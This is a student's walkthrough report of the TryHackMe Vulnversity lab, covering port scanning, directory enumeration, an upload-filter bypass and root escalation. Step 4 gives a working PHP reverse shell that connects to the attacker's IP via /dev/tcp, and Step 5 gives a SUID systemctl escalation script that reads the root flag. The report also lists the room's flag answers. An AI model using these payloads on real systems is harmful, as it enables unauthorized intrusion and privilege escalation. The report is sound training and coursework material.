# TryHackMe Lab 5 — Vulnversity Walkthrough

![Course](https://img.shields.io/badge/Course-IKB21403_Vulnerability_Analysis-blue)
![Lab](https://img.shields.io/badge/Lab_5-Vulnversity-green)
![Platform](https://img.shields.io/badge/Platform-TryHackMe-red)
![Access](https://img.shields.io/badge/Result-ROOT_Achieved-success)

| Item | Details |
|---|---|
| **Name** | Nur Auni Najiha Binti Mohd Zamri |
| **Student ID** | 52215125840 |
| **Group** | L01-B04 |
| **Lecturer** | Ts. Adani Kamal |
| **Room** | TryHackMe — Vulnversity |

---

## 1. Introduction

This report walks through my completion of the **Vulnversity** room on TryHackMe for Lab 5. The main goal was to get hands-on practice with a full penetration-testing workflow — starting from reconnaissance and enumeration, all the way to exploiting a vulnerable web application and escalating privileges to root on a Linux target, inside a safe and controlled lab environment.

What I enjoyed about this room is how each small finding fed directly into the next step, until a simple file-upload page ended up giving me complete control of the machine.

---

## 2. Objective

By the end of this lab, I aimed to:

- Scan the target to discover open ports and services using **Nmap**.
- Enumerate hidden directories on the web server using **Gobuster**.
- Bypass file-upload restrictions to gain **remote code execution**.
- Escalate privileges from a low-privileged web user to **root** and retrieve both flags.

---

## 3. Target

- **Platform:** TryHackMe (Vulnversity)
- **Target Machine IP:** `10.48.139.12`
- **Attacker Machine (AttackBox) IP:** `10.48.161.148`

> Note: Tasks 4 and 5 were completed in a follow-up lab session, where the target IP was `10.49.160.127` and the AttackBox IP was `10.49.135.197`. This is why the IP changes in some later screenshots.

---

## 4. Methodology

To keep my testing organized, I followed a standard four-stage penetration-testing methodology:

1. **Reconnaissance** — identify open ports and service versions with Nmap.
2. **Enumeration** — brute-force hidden web directories with Gobuster.
3. **Exploitation** — test upload filters, upload a `.phtml` reverse shell, and catch an interactive session.
4. **Privilege Escalation** — audit SUID binaries and exploit `/bin/systemctl` to gain root.

---

## 5. Step-by-Step Walkthrough

### Step 1 — Deploying the Machine

I started both the vulnerable lab machine and TryHackMe's browser-based AttackBox, which comes pre-loaded with the scanning and exploitation tools needed. After deploying the target, I waited about 4–5 minutes to let all background services finish booting before scanning.

![Deploy the machine and AttackBox](images/step1-deploy.png)

### Step 2 — Reconnaissance with Nmap

With the machine up, I ran a service-version scan to see which ports were open and what was listening:

```bash
nmap -sV 10.48.139.12
```

![Nmap service scan](images/step2-nmap.png)

**Finding — open ports:**

| Port | Service | Version |
|---|---|---|
| 21 | ftp | vsftpd 3.0.5 |
| 22 | ssh | OpenSSH 8.2p1 Ubuntu |
| 139 | netbios-ssn | Samba smbd 4.6.2 |
| 445 | netbios-ssn | Samba smbd 4.6.2 |
| 3128 | http-proxy | Squid http proxy 4.10 |
| 3333 | http | Apache httpd 2.4.41 (Ubuntu) |

**Interpretation:** The SSH and Apache banners showed the host is Ubuntu Linux. The key detail was that Apache was running on **port 3333**, not the usual port 80 — easy to miss, and the web app turned out to be the main way into the system.

### Step 3 — Directory Enumeration with Gobuster

With a web server confirmed on port 3333, I looked for hidden directories not linked on the main page:

```bash
gobuster dir -u http://10.48.139.12:3333 -w /usr/share/wordlists/dirbuster/directory-list-1.0.txt
```

![Gobuster directory scan](images/step3-gobuster.png)

**Finding:** Gobuster found four directories — `/images`, `/css`, `/js` (standard front-end folders) and **`/internal`** (Status 301), which immediately stood out. Opening `http://10.48.139.12:3333/internal/` in Firefox revealed a **file upload form** — a clear vector to test for unrestricted file upload.

![Internal upload form](images/step3-upload-form.png)

### Step 4 — Compromising the Webserver

First I had to find which file extensions the form accepted. Standard `.php` was blocked, so I tested common PHP alternatives (`.php`, `.php3`, `.php4`, `.php5`, `.phtml`) and confirmed that **`.phtml` bypassed the filter**.

I created a PHP reverse shell named `shell.phtml` pointing back to my AttackBox on port 1234:

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.49.135.197/1234 0>&1'"); ?>
```

Then I started a Netcat listener, uploaded `shell.phtml` through `/internal/index.php`, and browsed to `http://10.49.160.127:3333/internal/uploads/shell.phtml` to trigger it. Within seconds my listener caught an interactive shell as **www-data**:

```bash
nc -lvnp 1234
```

![Reverse shell caught as www-data](images/step4-reverse-shell.png)

From the shell I checked `/home` and found a user directory for **bill**, then read his user flag:

```bash
ls -la /home
cat /home/bill/user.txt
```

![User flag](images/step4-user-flag.png)

- **Webserver user:** `bill`
- **User flag:** `8bd7992fbe8a6ad22a63361004cfcedb`

### Step 5 — Privilege Escalation

As www-data I had limited permissions, so I searched for root-owned binaries with the **SUID bit** set (these run with the owner's privileges):

```bash
find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```

![SUID binary search](images/step5-suid-search.png)

**Finding:** Most results were normal system utilities, but **`/bin/systemctl`** stood out — `systemctl` manages system services and should never have the SUID bit set.

Because `/bin/systemctl` ran as root, I created a temporary systemd service that copies the root flag to a readable location, then linked and started it:

```bash
TF=$(mktemp).service
echo '[Service]
Type=oneshot
ExecStart=/bin/sh -c "cat /root/root.txt > /tmp/flag.txt && chmod 777 /tmp/flag.txt"
[Install]
WantedBy=multi-user.target' > $TF
/bin/systemctl link $TF
/bin/systemctl enable --now $TF
cat /tmp/flag.txt
```

![systemctl privilege escalation](images/step5-systemctl-exploit.png)

- **Notable SUID binary:** `/bin/systemctl`
- **Root flag:** `a58ff8579f0a9270368d33a9966c7fd5`

**ROOT access achieved.** (The prompt still shows `www-data` because the privileged action runs inside the service as root rather than dropping me into an interactive root shell — but the result is the same: the root-only file was read.)

---

## 6. Flags & Key Answers

| Item | Value |
|---|---|
| Blocked extension | `.php` |
| Allowed extension | `.phtml` |
| Webserver user | `bill` |
| **User flag** | `8bd7992fbe8a6ad22a63361004cfcedb` |
| Notable SUID binary | `/bin/systemctl` |
| **Root flag** | `a58ff8579f0a9270368d33a9966c7fd5` |

---

## 7. TryHackMe Task Completion (Evidence)

All room tasks were answered and marked correct on TryHackMe.

### Task 1 — Deploy the Machine

![Task 1 answers](images/task1-answers.png)

### Task 2 — Reconnaissance

Six open ports, Squid 4.10, Ubuntu, web server on port 3333, `-v` for verbose mode.

![Task 2 answers](images/task2-answers.png)

### Task 3 — Locating Directories

The upload form page is at `/internal/`.

![Task 3 answers](images/task3-answers.png)

### Task 4 — Compromise the Webserver

`.php` blocked, `.phtml` allowed, webserver user `bill`, and the user flag.

![Task 4 answers](images/task4-answers.png)

### Task 5 — Privilege Escalation

Unusual SUID binary `/bin/systemctl`, and the root flag.

![Task 5 answers](images/task5-answers.png)

---

## 8. Room Completion

The TryHackMe room page confirms **all five tasks completed — Room completed: 100%**.

![Room completed 100%](images/room-complete.png)

---

## 9. Conclusion

Completing the Vulnversity room gave me practical experience in how small misconfigurations chain together into a full compromise. Scanning first revealed the web server on the unusual port 3333, directory enumeration uncovered the `/internal/` upload page, and testing extensions showed `.php` was blocked while `.phtml` was allowed — letting me upload a reverse shell and land a www-data session to read `/home/bill/user.txt`. Finally, checking SUID binaries pointed straight to `/bin/systemctl`, which let me escalate to root and read `/root/root.txt`.

The biggest lesson for me was that no single flaw here was catastrophic on its own — it was the *chain* that mattered. In real systems, breaking this chain comes down to enforcing strict allow-lists on file uploads, blocking script execution inside upload directories, and regularly reviewing SUID permissions.

---

## 10. Reference

1. TryHackMe — Vulnversity Room: https://tryhackme.com/room/vulnversity
2. GTFOBins — systemctl (SUID privilege escalation): https://gtfobins.github.io/gtfobins/systemctl/
3. Nmap Reference Guide: https://nmap.org/book/man.html
4. Tools used: Nmap, Gobuster, Netcat, Linux `find` (SUID enumeration), systemctl.
5. 
